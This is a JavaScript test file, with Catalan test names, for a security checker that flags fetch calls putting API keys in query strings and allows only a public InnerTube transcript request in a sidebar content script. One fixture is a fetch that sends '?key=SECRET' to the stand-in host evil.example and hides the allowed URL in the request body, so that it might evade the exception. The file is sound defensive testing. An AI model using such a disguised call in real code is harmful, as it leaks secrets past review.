import { test } from "node:test";
import assert from "node:assert/strict";

import { findQueryKeyFetches, isAllowedPublicKeyFetch } from "../scripts/lib/security-checks.mjs";

test("findQueryKeyFetches: detecta fetch d'una línia amb ?key=", () => {
    const hits = findQueryKeyFetches('fetch("https://x/y?key=SECRET");');
    assert.equal(hits.length, 1);
    assert.equal(hits[0].line, 1);
});

test("findQueryKeyFetches: detecta fetch multilínia amb ?key=", () => {
    const src = 'const resp = await fetch(\n  `/youtubei/v1/get_transcript?key=${k}`,\n  { method: "POST" }\n);';
    const hits = findQueryKeyFetches(src);
    assert.equal(hits.length, 1);
    assert.equal(hits[0].line, 1, "la línia és la del fetch(");
});

test("findQueryKeyFetches: no detecta fetch sense cap key", () => {
    assert.deepEqual(findQueryKeyFetches('fetch("https://x/y")'), []);
    assert.deepEqual(findQueryKeyFetches('fetch("https://x/y?api_key=nope")'), []);
});

test("findQueryKeyFetches: també mira &key= dins de la finestra", () => {
    const hits = findQueryKeyFetches('fetch(url + "&key=SECRET")');
    assert.equal(hits.length, 1);
});

test("isAllowedPublicKeyFetch: només la clau pública d'InnerTube a content.js", () => {
    const transcript = {
        text: 'fetch(\n  `/youtubei/v1/get_transcript?key=${encodeURIComponent(apiKey)}`,\n  {}\n)',
    };
    assert.equal(isAllowedPublicKeyFetch("sidebar/content.js", transcript), true);
    assert.equal(isAllowedPublicKeyFetch("sidebar\\content.js", transcript), true);
    assert.equal(isAllowedPublicKeyFetch("sidebar/api.js", transcript), false);

    const otherKey = { text: 'fetch("https://x/y?key=SECRET")' };
    assert.equal(isAllowedPublicKeyFetch("sidebar/content.js", otherKey), false);
});

const GOOD = 'fetch(\n  `/youtubei/v1/get_transcript?key=${encodeURIComponent(apiKey)}`,\n  { method: "POST", body: JSON.stringify({ params }) }\n);';

test("isAllowedPublicKeyFetch: la crida real de content.js continua permesa", () => {
    assert.equal(isAllowedPublicKeyFetch("sidebar/content.js", { text: GOOD }), true);
});

test("isAllowedPublicKeyFetch: un altre fetch amb ?key= que només té la URL d'InnerTube a la finestra NO passa", () => {
    // L'excepció antiga acceptava qualsevol fetch si la URL d'InnerTube sortia dins dels 500 caràcters.
    const sneaky = 'fetch("https://evil.example/x?key=SECRET", { body: `/youtubei/v1/get_transcript?key=${k}` });';
    assert.equal(isAllowedPublicKeyFetch("sidebar/content.js", { text: sneaky }), false);
});

test("isAllowedPublicKeyFetch: la URL d'InnerTube no és el primer argument del fetch → no passa", () => {
    const other = 'fetch(otherUrl + "?key=" + secret, { x: `/youtubei/v1/get_transcript?key=${k}` });';
    assert.equal(isAllowedPublicKeyFetch("sidebar/content.js", { text: other }), false);
});

test("isAllowedPublicKeyFetch: un segon ?key= dins la mateixa crida NO passa", () => {
    const twice = 'fetch(`/youtubei/v1/get_transcript?key=${encodeURIComponent(apiKey)}`, { headers: { x: "a?key=SECRET" } });';
    assert.equal(isAllowedPublicKeyFetch("sidebar/content.js", { text: twice }), false);
});

test("isAllowedPublicKeyFetch: un ?key= d'una crida posterior dins la finestra no invalida la permesa", () => {
    const text = GOOD + '\nfetch("https://altre/y?key=SECRET");';
    assert.equal(isAllowedPublicKeyFetch("sidebar/content.js", { text }), true);
});

test("isAllowedPublicKeyFetch: només la clau passada per encodeURIComponent(apiKey)", () => {
    const hard = 'fetch(`/youtubei/v1/get_transcript?key=AIzaSECRETHARDCODED`, { method: "POST" });';
    assert.equal(isAllowedPublicKeyFetch("sidebar/content.js", { text: hard }), false);
});
